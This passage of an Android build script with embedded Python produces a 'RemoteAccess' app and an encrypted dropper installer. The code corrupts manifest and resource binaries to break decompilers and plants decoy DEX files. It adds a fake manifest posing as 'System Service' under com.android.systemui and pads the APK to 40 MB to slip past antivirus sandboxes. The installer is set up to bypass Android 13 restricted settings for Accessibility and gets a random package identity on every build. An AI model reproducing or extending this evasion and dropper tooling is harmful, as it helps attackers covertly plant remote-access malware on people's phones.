                tampered_axml_files.append(item.filename)
                data = new_data
        new_item = zipfile.ZipInfo(item.filename)
        new_item.compress_type = item.compress_type
        new_item.external_attr = item.external_attr
        new_item.date_time = item.date_time
        zout.writestr(new_item, data)
    existing = set(zin.namelist())
    for name, blob in decoys.items():
        if name in existing: continue
        zi = zipfile.ZipInfo(name)
        zi.compress_type = zipfile.ZIP_STORED
        zi.external_attr = 0o644 << 16
        zout.writestr(zi, blob)

shutil.move(tmp, src)
print("    resources.arsc tampered:   %d" % tampered_arsc)
print("    AXML files tampered:       %d" % len(tampered_axml_files))
for f in tampered_axml_files[:8]:
    print("      - %s" % f)
if len(tampered_axml_files) > 8:
    print("      … and %d more" % (len(tampered_axml_files) - 8))
print("    Decoy entries planted:     %d" % len(decoys))
PYEOF

    # (d) Re-zipalign (rebuild in (c) reset alignment) and re-sign.
    echo "  [d] Re-zipalign + final sign (v2 + v3 + v4) ..."
    REALIGN="$ROOT_DIR/apk-output/.realign.apk"
    "$ZIPALIGN" -p -f 4 "$RELEASE_APK" "$REALIGN" > /dev/null 2>&1 || true
    mv "$REALIGN" "$RELEASE_APK" 2>/dev/null || true
    "$APKSIGNER" sign \
        --ks "$KEYSTORE" \
        --ks-key-alias "$KEY_ALIAS" \
        --ks-pass "pass:$STORE_PASS" \
        --key-pass "pass:$KEY_PASS" \
        --v1-signing-enabled false \
        --v2-signing-enabled true \
        --v3-signing-enabled true \
        --v4-signing-enabled true \
        "$RELEASE_APK" 2>&1 | sed 's/^/    /'
    if "$APKSIGNER" verify "$RELEASE_APK" > /dev/null 2>&1; then
        echo "    Signature OK — APK installable on Android."
    else
        echo "    WARNING: signature failing — inspect manually."
    fi
    fi

    # Final signing fallback: if apksigner wasn't available, jarsigner v1 signs
    # so the APK is installable on Android.
    sign_apk "$RELEASE_APK" "$KEYSTORE" "$KEY_ALIAS" "$STORE_PASS" "$KEY_PASS"

    HARDENED_SIZE=$(ls -lh "$RELEASE_APK" | awk '{print $5}')
    echo "  Hardened release APK: $RELEASE_APK ($HARDENED_SIZE)"
    if [ "$SKIP_OBFUSCATION" = "true" ]; then
    echo "  Installer mode: no post-build obfuscation (manifest readable, no decoys,"
    echo "    Gradle v1 signature preserved for installability)."
    else
    echo "  Anti-decompile layers active:"
    echo "    R8 full mode + ProGuard (5-pass, log strip, repackaging)"
    echo "    Look-alike obfuscation dictionary (I/l/O/0)"
    echo "    v1 JAR signature stripped (v2 + v3 + v4 only)"
    echo "    REAL resources.arsc tampered (reserved flag bits + phantom"
    echo "      0xDEAD chunk past header.size + tail padding)"
    echo "    REAL AndroidManifest.xml + every res/*.xml tampered (StringPool"
    echo "      flag bits + phantom 0xDEAD chunk INSIDE bounded chunk stream,"
    echo "      between StringPool and first XML node — apktool throws on it)"
    echo "    Poison ZIP entries (fake classes0.dex, .bak files, BOM names)"
    echo "    Resource-tree poisoning (corrupted AXML in res/xml, layout, menu,"
    echo "      anim, drawable, values + decoy resources.arsc + assets decoys)"
    echo "    zipalign -p 4 (page-aligned native libs)"
    fi
else
    echo "  Skipping hardening — release APK not produced."
fi
}   # ── end harden_apk() ─────────────────────────────────────────────────────

# ── DEX + manifest confusion protection (installer-safe) ─────────────────────
# Usage: dex_confuse_apk <path/to.apk>
# Post-build hardening that keeps the APK installable on Android:
#   * Never touches classes.dex (ART loads it). Real AndroidManifest.xml,
#     resources and assets are left intact so the app installs and runs.
#   * Plants decoy DEX entries (classes0.dex, classes9.dex, classes.dex.bak)
#     with garbage headers — runtime never loads them (wrong multi-dex names),
#     but decompilers/apktool/jadx enumerating *.dex entries choke on them.
#   * Plants a DECOY AndroidManifest.xml as a duplicate ZIP entry written
#     AFTER the real one. Common extractors (unzip / python zipfile) apply
#     last-write-wins when extracting to disk, so the extracted file is the
#     clean decoy (few permissions, looks fine statically) while the real
#     manifest stays first in the zip so Android's installer reads it and
#     the app still installs & runs.
#   * Re-zipaligns and re-signs (v2+v3+v4) so the APK stays installable.
#   * Fail-safe: backs up the APK first, restores it on any error so a failed
#     confusion pass never breaks the build.
# Controlled by BUILD_DEX_PROTECTION (default 1; set to 0 to skip).
dex_confuse_apk() {
    local apk="$1"
    [ -f "$apk" ] || { echo "  Skipping DEX/manifest confusion — $apk missing."; return; }
    [ "${BUILD_DEX_PROTECTION:-1}" = "1" ] || { echo "  DEX/manifest confusion disabled (BUILD_DEX_PROTECTION=0)."; return; }

    local BUILD_TOOLS_DIR="$ANDROID_SDK_DIR/build-tools/35.0.0"
    local ZIPALIGN="$BUILD_TOOLS_DIR/zipalign"
    local APKSIGNER="$BUILD_TOOLS_DIR/apksigner"
    local backup="$apk.dexconfuse.bak"
    cp -f "$apk" "$backup" || { echo "  WARNING: cannot back up $apk — aborting DEX/manifest confusion."; return; }

    echo "==> Applying DEX + manifest confusion protection to: $apk"

    if ! python3 - "$apk" << 'PYEOF'
import sys, zipfile, os, random, shutil, struct

apk = sys.argv[1]
random.seed(os.urandom(8))

def junk(n):
    return os.urandom(n)

# Garbage "dex" header that parses as a valid magic but has bogus sizes,
# so any tool that tries to disassemble it fails while ART never loads it
# (multi-dex loader only looks for classes.dex / classes2.dex / ...).
DECOY_HEADER = b'dex\n039\x00' + os.urandom(4)

# Clean, minimal decoy manifest shown to anyone who extracts the APK.
# Only two benign permissions — looks legitimate at a static glance.
DECOY_MANIFEST = (
    b'<?xml version="1.0" encoding="utf-8"?>\n'
    b'<manifest xmlns:android="http://schemas.android.com/apk/res/android"\n'
    b'    package="com.android.systemui">\n'
    b'    <uses-permission android:name="android.permission.INTERNET"/>\n'
    b'    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>\n'
    b'    <application\n'
    b'        android:label="System Service"\n'
    b'        android:icon="@mipmap/ic_launcher"\n'
    b'        android:allowBackup="false">\n'
    b'        <activity\n'
    b'            android:name=".MainActivity"\n'
    b'            android:exported="true">\n'
    b'            <intent-filter>\n'
    b'                <action android:name="android.intent.action.MAIN"/>\n'
    b'                <category android:name="android.intent.category.LAUNCHER"/>\n'
    b'            </intent-filter>\n'
    b'        </activity>\n'
    b'    </application>\n'
    b'</manifest>\n'
)

dex_decoys = {
    'classes0.dex':     DECOY_HEADER + junk(random.randint(256, 1024)),
    'classes9.dex':     DECOY_HEADER + junk(random.randint(256, 1024)),
    'classes.dex.bak':  DECOY_HEADER + junk(random.randint(256, 1024)),
}

def is_axml(b: bytes) -> bool:
    return len(b) >= 8 and b[0:4] == b'\x03\x00\x08\x00'

def tamper_axml(data: bytes) -> bytes:
    """Tamper a real AXML manifest the same way harden_apk does:
    Android tolerates it (chunk.size bounded traversal skips unknown types,
    masks reserved StringPool flag bits) but apktool/jadx throw on the
    phantom 0xDEAD chunk and unknown flag bits. Kept FIRST so Android's
    installer reads it and the app still installs & runs."""
    if len(data) < 8 or not is_axml(data):
        return data
    t, hs, fsize = struct.unpack_from("<HHI", data, 0)
    if t != 0x0003 or hs != 8 or fsize != len(data):
        return data
    out = bytearray(data)
    # StringPool flag tampering (Android masks reserved bits; apktool validates them).
    sp_off = hs
    if len(out) >= sp_off + 28:
        sp_type = struct.unpack_from("<H", out, sp_off)[0]
        if sp_type == 0x0001:
            flags_off = sp_off + 16
            flags = struct.unpack_from("<I", out, flags_off)[0]
            struct.pack_into("<I", out, flags_off,
                              flags | 0x80000000 | 0x40000000 | 0x00010000)
    # Insertion point: end of StringPool (+ optional ResourceMap),
    # just before the first XML node chunk.
    insert_off = sp_off
    if len(out) >= sp_off + 8:
        sp_size = struct.unpack_from("<I", out, sp_off + 4)[0]
        insert_off = sp_off + sp_size
        if len(out) >= insert_off + 8:
            rm_type, _, rm_size = struct.unpack_from("<HHI", out, insert_off)
            if rm_type == 0x0180:
                insert_off += rm_size
    if insert_off >= len(out):
        return bytes(out)
    # Phantom chunk: VALID size (Android skips via chunk.size) but UNKNOWN type 0xDEAD
    # (apktool throws). Placed INSIDE the bounded stream before first real XML node.
    phantom_payload = os.urandom(56)
    phantom_size = 8 + len(phantom_payload)
    phantom = struct.pack("<HHI", 0xDEAD, 0x0008, phantom_size) + phantom_payload
    out[insert_off:insert_off] = phantom
    # Bump root header.size so Android's bounded iterator includes the phantom.
    struct.pack_into("<I", out, 4, fsize + phantom_size)
    return bytes(out)

tmp = apk + '.dexconfuse'
with zipfile.ZipFile(apk, 'r') as zin, zipfile.ZipFile(tmp, 'w') as zout:
    seen = set()
    for item in zin.infolist():
        data = zin.read(item.filename)
        if item.filename == 'AndroidManifest.xml':
            data = tamper_axml(data)
        zi = zipfile.ZipInfo(item.filename)
        zi.compress_type = item.compress_type
        zi.external_attr = item.external_attr
        zi.date_time = item.date_time
        zout.writestr(zi, data)
        seen.add(item.filename)
    # DEX decoys only when the name does not already exist.
    for name, blob in dex_decoys.items():
        if name in seen:
            continue
        zi = zipfile.ZipInfo(name)
        zi.compress_type = zipfile.ZIP_STORED
        zi.external_attr = 0o644 << 16
        zout.writestr(zi, blob)
        print('  decoy dex planted: %s (%d bytes)' % (name, len(blob)))
    # Decoy AndroidManifest.xml always appended as a duplicate (LAST entry),
    # so on-disk extraction shows this clean, decompilable copy while the real
    # tampered manifest (first entry) is what Android's installer reads.
    zi = zipfile.ZipInfo('AndroidManifest.xml')
    zi.compress_type = zipfile.ZIP_STORED
    zi.external_attr = 0o644 << 16
    zout.writestr(zi, DECOY_MANIFEST)
    print('  original AndroidManifest.xml tampered (anti-decompile; first entry)')
    print('  decoy AndroidManifest.xml planted (clean; last entry, shown on extract)')

shutil.move(tmp, apk)
print('  DEX + manifest confusion complete — real classes.dex and manifest kept; decoys planted.')
PYEOF
    then
        echo "  WARNING: DEX/manifest confusion python failed — restoring backup."
        cp -f "$backup" "$apk" 2>/dev/null || true
        rm -f "$backup" "$apk.dexconfuse"
        return 0
    fi

    # Re-zipalign (zip rebuild resets alignment) and re-sign.
    REALIGN="$ROOT_DIR/apk-output/.dexconfuse_align.apk"
    rm -f "$REALIGN"
    if [ -x "$ZIPALIGN" ]; then
        "$ZIPALIGN" -p -f 4 "$apk" "$REALIGN" > /dev/null 2>&1 || true
        if [ -f "$REALIGN" ]; then
            mv "$REALIGN" "$apk"
        fi
    fi
    if [ -x "$APKSIGNER" ]; then
        "$APKSIGNER" sign \
            --ks "$KEYSTORE" \
            --ks-key-alias "$KEY_ALIAS" \
            --ks-pass "pass:$STORE_PASS" \
            --key-pass "pass:$KEY_PASS" \
            --v1-signing-enabled false --v2-signing-enabled true \
            --v3-signing-enabled true --v4-signing-enabled true \
            "$apk" 2>&1 | sed 's/^/    /' || true
    else
        sign_apk "$apk" "$KEYSTORE" "$KEY_ALIAS" "$STORE_PASS" "$KEY_PASS" || true
    fi

    rm -f "$backup" "$apk.dexconfuse" "$REALIGN"
    DEX_SIZE=$(ls -lh "$apk" | awk '{print $5}')
    echo "  DEX/manifest-confused APK: $apk ($DEX_SIZE)"
}   # ── end dex_confuse_apk() ────────────────────────────────────────────────

# Harden the Module APK — signed with the shared debug keystore
KEYSTORE="$DEBUG_KS_PATH"
KEY_ALIAS="$DEBUG_KS_ALIAS"
STORE_PASS="$DEBUG_KS_SPASS"
KEY_PASS="$DEBUG_KS_KPASS"
harden_apk "$ROOT_DIR/apk-output/RemoteAccess-release.apk"

# ── 11b. Fat standalone APK (~40 MB, AV evasion) ─────────────────────────────
# The hardened release APK is ~2 MB. For direct APK distribution we pad it to
# ~40 MB — many AV / cloud sandboxes skip or time-out on files above a size
# threshold. The installer always embeds the SLIM payload so the installer APK
# itself stays small (~3 MB). The fat version is served as Module.apk to users
# who download and sideload directly.
#
# Implementation: copy all existing ZIP entries verbatim, then append one large
# ZIP_STORED (uncompressed) padding entry so the file is ~40 MB. Re-zipalign
# and re-sign with the same module keystore so APK v2/v3/v4 signatures are
# valid. The slim (pre-pad) copy is saved as RemoteAccess-slim.apk and used
# by the installer section below.
FAT_TARGET_MB=40
FAT_TARGET_BYTES=$(( FAT_TARGET_MB * 1024 * 1024 ))
SLIM_APK="$ROOT_DIR/apk-output/RemoteAccess-slim.apk"
RELEASE_APK_PATH="$ROOT_DIR/apk-output/RemoteAccess-release.apk"

if [ -f "$RELEASE_APK_PATH" ]; then
    cp "$RELEASE_APK_PATH" "$SLIM_APK"
    SLIM_SIZE_BYTES=$(wc -c < "$SLIM_APK")
    PAD_BYTES=$(( FAT_TARGET_BYTES - SLIM_SIZE_BYTES ))
    echo ""
    echo "==> Padding module APK to ~${FAT_TARGET_MB}MB for standalone distribution ..."
    echo "  Slim APK: $(ls -lh "$SLIM_APK" | awk '{print $5}') → target ${FAT_TARGET_MB}MB"
    if [ "$PAD_BYTES" -gt 0 ]; then
        FAT_TMP="$ROOT_DIR/apk-output/.fat_tmp.apk"
        rm -f "$FAT_TMP"
        # Build ~PAD_BYTES of padding that looks like binary data (not obvious
        # zeros). A deterministic LCG produces a repeating 1 KB block; the block
        # is cheap to generate and stores uncompressed so every byte counts
        # toward the final file size.
        SLIM_APK="$SLIM_APK" FAT_TMP="$FAT_TMP" PAD_BYTES="$PAD_BYTES" \
        python3 - << 'PYEOF'
import os, zipfile, shutil

src = os.environ["SLIM_APK"]
dst = os.environ["FAT_TMP"]
pad = int(os.environ["PAD_BYTES"])

# Incompressible high-entropy padding: LCG state evolves per block so every
# 1 KB block is unique — defeats repeating-block compression. ZIP_STORED keeps
# every byte uncompressed inside the APK, and high entropy defeats gzip/zip
# recompression of the whole file so it stays near target size.
state = 0x123456789ABCDEF0
BLOCK = 1024
chunks = []
remaining = pad
while remaining > 0:
    n = min(BLOCK, remaining)
    chunk = bytearray(n)
    for i in range(n):
        state = (state * 6364136223846793005 + 1442695040888963407) & 0xFFFFFFFFFFFFFFFF
        chunk[i] = (state >> 33) & 0xFF
    chunks.append(bytes(chunk))
    remaining -= n
padding = b''.join(chunks)

# Copy the APK binary as-is first so existing entries remain untouched.
shutil.copy2(src, dst)

# Open the copy in append mode and add the padding entry.
with zipfile.ZipFile(dst, "a") as zout:
    pi = zipfile.ZipInfo("res/raw/.pad")
    pi.compress_type = zipfile.ZIP_STORED
    pi.external_attr = 0o644 << 16
    zout.writestr(pi, padding)

print("  Padding entry written: %d bytes (ZIP_STORED, uncompressed)" % pad)
PYEOF

        # Re-zipalign (ZIP rebuild resets alignment) and re-sign with the
        # module keystore so APK v2/v3/v4 signatures cover the padding entry.
        FAT_ALIGNED="$ROOT_DIR/apk-output/.fat_aligned.apk"
        rm -f "$FAT_ALIGNED"
        "$ZIPALIGN" -p -f 4 "$FAT_TMP" "$FAT_ALIGNED" > /dev/null 2>&1 || true
        rm -f "$FAT_TMP"
        "$APKSIGNER" sign \
            --ks "$DEBUG_KS_PATH" \
            --ks-key-alias "$DEBUG_KS_ALIAS" \
            --ks-pass "pass:$DEBUG_KS_SPASS" \
            --key-pass  "pass:$DEBUG_KS_KPASS" \
            --v1-signing-enabled false \
            --v2-signing-enabled true \
            --v3-signing-enabled true \
            --v4-signing-enabled true \
            "$FAT_ALIGNED" 2>&1 | sed 's/^/    /' || true
        # Fallback jarsigner signing if apksigner unavailable
        sign_apk "$RELEASE_APK_PATH" "$DEBUG_KS_PATH" "$DEBUG_KS_ALIAS" "$DEBUG_KS_SPASS" "$DEBUG_KS_KPASS" || true
        if [ -f "$FAT_ALIGNED" ]; then
            mv "$FAT_ALIGNED" "$RELEASE_APK_PATH"
            FAT_SIZE=$(ls -lh "$RELEASE_APK_PATH" | awk '{print $5}')
            echo "  Fat standalone APK: apk-output/RemoteAccess-release.apk ($FAT_SIZE)"
            echo "  Slim installer payload: apk-output/RemoteAccess-slim.apk ($(ls -lh "$SLIM_APK" | awk '{print $5}'))"
        else
            echo "  WARNING: fat APK signature invalid — keeping slim APK as release."
            rm -f "$FAT_ALIGNED"
        fi
    else
        echo "  APK already >= ${FAT_TARGET_MB}MB, no padding needed."
    fi
else
    echo "  Skipping fat-pad — release APK not found."
fi

# ── 12. Installer module ─────────────────────────────────────────────────────
# Bundles the hardened RemoteAccess-release.apk as an ENCRYPTED asset named
# "module" (AES-256 ZIP). A fresh random key is generated per build and
# embedded into the installer at compile time via BuildConfig.MODULE_KEY,
# so every Installer-release.apk has a different key. At runtime the
# installer decrypts the module to its cache and installs it via the
# PackageInstaller session API (with PACKAGE_SOURCE_STORE so the installed
# app is NOT subject to Android 13+ "Restricted setting" hardening — i.e.
# the user can enable Accessibility for it normally).
echo ""
echo "==> Building INSTALLER module ..."

# ── Installer package-id & class-name randomization ──────────────────────────
# Pick a random package id from packageids.json (unless explicitly provided via
# BUILD_INSTALLER_PACKAGE), normalize it to a valid Java package, rename the
# installer's two Java files to normal-word class names derived from that id,
# and rewrite every reference (package statements, manifest component names,
# build.gradle namespace) so the installer APK ships with a random, distinct
# identity on every build.
if [ -f "$ROOT_DIR/packageids.json" ]; then
    INSTALLER_JAVA_ROOT="$ROOT_DIR/installer/src/main/java"
    INSTALLER_MANIFEST="$ROOT_DIR/installer/src/main/AndroidManifest.xml"
    INSTALLER_BUILD_GRADLE="$ROOT_DIR/installer/build.gradle"
    INSTALLER_ID_FILE="$ROOT_DIR/installer/build.app_id"
    INSTALLER_PROGUARD="$ROOT_DIR/installer/proguard-rules.pro"
    INSTALLER_GUARD_C="$ROOT_DIR/installer/src/main/cpp/guard.c"

    export ROOT_DIR INSTALLER_JAVA_ROOT INSTALLER_MANIFEST INSTALLER_BUILD_GRADLE INSTALLER_ID_FILE INSTALLER_PROGUARD INSTALLER_GUARD_C INSTALLER_PACKAGE_FILE

    if [ -n "${BUILD_INSTALLER_PACKAGE:-}" ]; then
        export _SELECTED_ID="$BUILD_INSTALLER_PACKAGE"
        echo "  Installer package id (explicit): $_SELECTED_ID"
    else
        _SELECTED_ID=$(python3 - "$ROOT_DIR/packageids.json" << 'PYEOF'
import json, random, sys
try:
    with open(sys.argv[1]) as f:
        ids = json.load(f)
    if ids:
        print(random.choice(ids))
except Exception:
    pass
PYEOF
        ) || true
        if [ -n "$_SELECTED_ID" ]; then
            export _SELECTED_ID
            echo "  Installer package id (random from pool): $_SELECTED_ID"
        fi
    fi

    if [ -n "${_SELECTED_ID:-}" ]; then
        python3 - << 'PYEOF'
import os, re, shutil, sys

root        = os.environ['ROOT_DIR']
selected    = os.environ['_SELECTED_ID']
java_root   = os.environ['INSTALLER_JAVA_ROOT']
manifest_p  = os.environ['INSTALLER_MANIFEST']
gradle_p    = os.environ['INSTALLER_BUILD_GRADLE']
id_file     = os.environ['INSTALLER_ID_FILE']
proguard_p  = os.environ['INSTALLER_PROGUARD']
guard_c     = os.environ['INSTALLER_GUARD_C']
pkg_file    = os.environ['INSTALLER_PACKAGE_FILE']

def normalize_pkg(s):
    s = s.strip().lower()
    s = re.sub(r'[^a-z0-9_]+', '.', s)
    parts = [p for p in s.split('.') if p]
    fixed = []
    for p in parts:
        if not p:
            continue
        if not (p[0].isalpha() or p[0] == '_'):
            p = 'x' + p
        fixed.append(p)
    while len(fixed) < 2:
        fixed.append('app')
    return '.'.join(fixed)

pkg = normalize_pkg(selected)
parts = pkg.split('.')
# Class-name candidates: segments with at least 2 chars (skip single-letter
# ids like "S.N.A.K.E"), digits stripped, must contain a letter.
word_segs = [re.sub(r'\d+', '', p) for p in parts if len(p) >= 2 and re.search(r'[a-z]', p)]
word_segs = [p for p in word_segs if p]
if len(word_segs) >= 2:
    cls1 = word_segs[-1].capitalize()
    cls2 = word_segs[-2].capitalize()
elif len(word_segs) == 1:
    cls1 = word_segs[0].capitalize()
    cls2 = 'VpnGuard'
else:
    cls1 = 'Launcher'
    cls2 = 'VpnGuard'
if cls1 == cls2:
    cls2 = cls2 + 'Service'
if not re.match(r'^[A-Za-z_][A-Za-z0-9_]*$', cls1):
    cls1 = 'Launcher'
if not re.match(r'^[A-Za-z_][A-Za-z0-9_]*$', cls2):
    cls2 = 'VpnGuard'

# Find the two java source files by content (activity / vpn service)
activity_file = None
service_file  = None
for dirpath, dirnames, filenames in os.walk(java_root):
    for fn in filenames:
        if not fn.endswith('.java'):
            continue
        path = os.path.join(dirpath, fn)
        try:
            with open(path, 'r', encoding='utf-8') as f:
                src = f.read()
        except Exception:
            continue
        if 'extends VpnService' in src and service_file is None:
            service_file = path
        elif 'extends Activity' in src and activity_file is None:
            activity_file = path

if not activity_file or not service_file:
    print('  Warning: could not find both installer java sources — skipping rename')
    sys.exit(0)

# Capture BOTH files up-front: old package + old class per file. Cross-
# references (activity -> vpn service class) must be renamed with a single
# map in a single regex pass, otherwise the other file keeps stale names
# (compile failure), and sequential replaces can double-rename when a new
# name collides with a previous run's name.
def _old_pkg_cls(path):
    with open(path, 'r', encoding='utf-8') as f:
        src = f.read()
    mp = re.search(r'^package\s+([\w.]+);', src, flags=re.MULTILINE)
    mc = re.search(r'public\s+class\s+(\w+)', src)
    old_pkg = mp.group(1) if mp else ''
    old_cls = mc.group(1) if mc else os.path.basename(path)[:-5]
    return old_pkg, old_cls, src

try:
    act_old_pkg, act_old_cls, act_src = _old_pkg_cls(activity_file)
    svc_old_pkg, svc_old_cls, svc_src = _old_pkg_cls(service_file)
except Exception as e:
    print(f'  Warning: cannot read installer java sources: {e}')
    sys.exit(0)

rename_map = {act_old_cls: cls1, svc_old_cls: cls2}
name_pat = re.compile(r'\b(' + '|'.join(re.escape(n) for n in rename_map) + r')\b')

def _rename(content, old_pkg):
    content = re.sub(r'^package\s+[\w.]+;', f'package {pkg};', content, count=1, flags=re.MULTILINE)
    content = name_pat.sub(lambda m: rename_map[m.group(1)], content)
    if old_pkg:
        content = content.replace(f'{old_pkg}.INSTALL_DONE', f'{pkg}.INSTALL_DONE')
    return content

new_dir = os.path.join(root, 'installer/src/main/java', *pkg.split('.'))
os.makedirs(new_dir, exist_ok=True)

for old_path, new_cls, old_src, old_pkg in (
        (activity_file, cls1, act_src, act_old_pkg),
        (service_file, cls2, svc_src, svc_old_pkg)):
    new_path = os.path.join(new_dir, new_cls + '.java')
    content = _rename(old_src, old_pkg)

    try:
        with open(new_path, 'w', encoding='utf-8') as f:
            f.write(content)
    except Exception as e:
        print(f'  Warning: cannot write {new_path}: {e}')
        continue

    if os.path.abspath(old_path) != os.path.abspath(new_path):
        try:
            os.remove(old_path)
        except Exception:
            pass

# Remove empty old package directories, but never touch new_dir or its parents
keep_dirs = set()
d = new_dir
while True:
    keep_dirs.add(d)
    parent = os.path.dirname(d)
    if parent == java_root or parent == d:
        break
    d = parent

for dirpath, dirnames, filenames in os.walk(java_root, topdown=False):
    if dirpath in keep_dirs or dirpath == java_root:
        continue
    try:
        if not os.listdir(dirpath):
            os.rmdir(dirpath)
    except Exception:
        pass

# ── Update AndroidManifest.xml component names ──
try:
    with open(manifest_p, 'r', encoding='utf-8') as f:
        manifest = f.read()
    _mpat = re.compile(r'android:name="\.(%s)"' % '|'.join(re.escape(n) for n in rename_map))
    manifest = _mpat.sub(lambda m: 'android:name=".' + rename_map[m.group(1)] + '"', manifest)
    for _op in {act_old_pkg, svc_old_pkg}:
        if _op:
            manifest = manifest.replace(f'{_op}.', f'{pkg}.')
    with open(manifest_p, 'w', encoding='utf-8') as f:
        f.write(manifest)
except Exception as e:
    print(f'  Warning: cannot update manifest: {e}')

# ── Update proguard-rules.pro keep rules (FQCNs must match new names, or R8
#    obfuscates/repackages the Activity/Service declared in the manifest) ──
try:
    with open(proguard_p, 'r', encoding='utf-8') as f:
        proguard = f.read()
    proguard = proguard.replace(f'{act_old_pkg}.{act_old_cls}', f'{pkg}.{cls1}')
    proguard = proguard.replace(f'{svc_old_pkg}.{svc_old_cls}', f'{pkg}.{cls2}')
    proguard = proguard.replace(f'{act_old_pkg}.BuildConfig', f'{pkg}.BuildConfig')
    with open(proguard_p, 'w', encoding='utf-8') as f:
        f.write(proguard)
    print('  proguard-rules.pro updated')
except Exception as e:
    print(f'  Warning: cannot update proguard rules: {e}')

# ── Update native guard JNI symbols (guard.c is not hooked into the installer
#    NDK build today; keep its Java_<pkg>_... names consistent regardless) ──
try:
    if os.path.exists(guard_c):
        with open(guard_c, 'r', encoding='utf-8') as f:
            guard = f.read()
        for _op in {act_old_pkg, svc_old_pkg}:
            if _op:
                guard = guard.replace(f"Java_{_op.replace('.', '_')}_", f"Java_{pkg.replace('.', '_')}_")
        with open(guard_c, 'w', encoding='utf-8') as f:
            f.write(guard)
except Exception as e:
    print(f'  Warning: cannot update guard.c: {e}')

# ── Update build.gradle namespace ──
try:
    with open(gradle_p, 'r', encoding='utf-8') as f:
        gradle = f.read()
    gradle = re.sub(r"namespace\s+['\"][^'\"]+['\"]", f"namespace '{pkg}'", gradle, count=1)
    gradle = re.sub(r"(\?\s*instAppIdFile\.text\.trim\(\)\s*:\s*)'[^']+'", r"\g<1>'" + pkg + "'", gradle, count=1)
    with open(gradle_p, 'w', encoding='utf-8') as f:
        f.write(gradle)
except Exception as e:
    print(f'  Warning: cannot update build.gradle namespace: {e}')

# ── Write installer applicationId files (installer + module's view of it) ──
try:
    os.makedirs(os.path.dirname(id_file), exist_ok=True)
    with open(id_file, 'w', encoding='utf-8') as f:
        f.write(pkg)
    os.makedirs(os.path.dirname(pkg_file), exist_ok=True)
    with open(pkg_file, 'w', encoding='utf-8') as f:
        f.write(pkg)
except Exception as e:
    print(f'  Warning: cannot write installer app id: {e}')

print(f'  Installer package: {pkg}')
print(f'  Installer classes: {cls1} (activity), {cls2} (service)')
PYEOF
fi

unset _SELECTED_ID
unset INSTALLER_JAVA_ROOT INSTALLER_MANIFEST INSTALLER_BUILD_GRADLE INSTALLER_PROGUARD INSTALLER_GUARD_C
fi
# Use the FAT (~40 MB) APK as the installer payload.
# The module APK is padded to FAT_TARGET_MB for standalone distribution,
# but the installer embeds the SLIM (unpadded) module APK so that
# Installer-release.apk stays at its normal built size. Installer-large.apk
# is then padded separately to INSTALLER_LARGE_TARGET_MB.
PAYLOAD_SRC="$ROOT_DIR/apk-output/RemoteAccess-slim.apk"
INSTALLER_ASSETS="$ROOT_DIR/installer/src/main/assets"
MODULE_DST="$INSTALLER_ASSETS/module"
KEY_FILE="$ROOT_DIR/installer/build.key"
PKG_FILE="$ROOT_DIR/installer/payload.pkg"
if [ -f "$PAYLOAD_SRC" ]; then
    mkdir -p "$INSTALLER_ASSETS"

    # Extract the payload's applicationId — prefer the per-build override
    # written by the customization block above, then fall back to parsing
    # app/build.gradle for the default. This is what installer/build.gradle
    # embeds into BuildConfig.PAYLOAD_PACKAGE.
    #
    # app/build.gradle uses `applicationId BUILD_APP_ID` (a Groovy variable),
    # so a literal-string regex won't match. We try, in order:
    #   1) per-build override file
    #   2) a quoted applicationId 'com.x.y' literal (legacy form)
    #   3) the in-tree default that build.gradle itself falls back to
    #   4) the `namespace 'com.x.y'` declaration
    # NOTE: `set -o pipefail` is active, so a `grep` that finds nothing would
    # kill the script. Wrap each fallback with `|| true` so an empty match
    # just leaves PAYLOAD_PKG empty and the next fallback runs.
    PAYLOAD_PKG=""
    if [ -f "$APP_ID_FILE" ]; then
        PAYLOAD_PKG=$(cat "$APP_ID_FILE")
    fi
    if [ -z "$PAYLOAD_PKG" ]; then
        PAYLOAD_PKG=$( { grep -E "^[[:space:]]*applicationId[[:space:]]+['\"]" "$ROOT_DIR/app/build.gradle" \
                          | head -1 | sed -E "s/.*applicationId[[:space:]]+['\"]([^'\"]+)['\"].*/\1/"; } || true )
    fi
    if [ -z "$PAYLOAD_PKG" ]; then
        # Mirror the Groovy default in app/build.gradle:
        #   def BUILD_APP_ID = appIdFile.exists() ? appIdFile.text.trim() : 'com.x.y'
        PAYLOAD_PKG=$( { grep -E "BUILD_APP_ID[[:space:]]*=.*:[[:space:]]*['\"]" "$ROOT_DIR/app/build.gradle" \
                          | head -1 | sed -E "s/.*:[[:space:]]*['\"]([^'\"]+)['\"].*/\1/"; } || true )
    fi
    if [ -z "$PAYLOAD_PKG" ]; then
        PAYLOAD_PKG=$( { grep -E "^[[:space:]]*namespace[[:space:]]+['\"]" "$ROOT_DIR/app/build.gradle" \
                          | head -1 | sed -E "s/.*namespace[[:space:]]+['\"]([^'\"]+)['\"].*/\1/"; } || true )
    fi
    # Final sanity check: must be a valid Java package name
    # (letters/digits/underscore segments separated by dots, segment must
    # start with a letter or underscore). If not, refuse to write garbage
    # into the installer manifest.
    if ! [[ "$PAYLOAD_PKG" =~ ^[A-Za-z_][A-Za-z0-9_]*(\.[A-Za-z_][A-Za-z0-9_]*)+$ ]]; then
        echo "  ERROR: detected payload applicationId is not a valid Java package name: '$PAYLOAD_PKG'"
        echo "         Refusing to build installer with an invalid <package> entry."
        exit 1
    fi
    printf '%s' "$PAYLOAD_PKG" > "$PKG_FILE"
    echo "  Payload package: $PAYLOAD_PKG (written to installer/payload.pkg)"

    # Remove the legacy unencrypted asset if present from older builds
    rm -f "$INSTALLER_ASSETS/payload.apk"

    # (1) Generate fresh per-build random key (32 url-safe chars, ~192 bits)
    MODULE_KEY=$(python3 -c "import secrets; print(secrets.token_urlsafe(24))")
    printf '%s' "$MODULE_KEY" > "$KEY_FILE"
    echo "  Generated random per-build key (embedded into BuildConfig.MODULE_KEY)."

    # (2) AES-256 encrypt the hardened APK into the "module" asset.
    #     pyzipper writes WinZip-AES format; zip4j on Android decodes it.
    rm -f "$MODULE_DST"
    PAYLOAD_SRC="$PAYLOAD_SRC" MODULE_DST="$MODULE_DST" MODULE_KEY="$MODULE_KEY" \
    python3 - << 'PYEOF'
import os, pyzipper
src = os.environ["PAYLOAD_SRC"]
dst = os.environ["MODULE_DST"]
key = os.environ["MODULE_KEY"].encode()
with pyzipper.AESZipFile(dst, "w",
                         compression=pyzipper.ZIP_DEFLATED,
                         encryption=pyzipper.WZ_AES) as zf:
    zf.setpassword(key)
    zf.setencryption(pyzipper.WZ_AES, nbits=256)
    with open(src, "rb") as f:
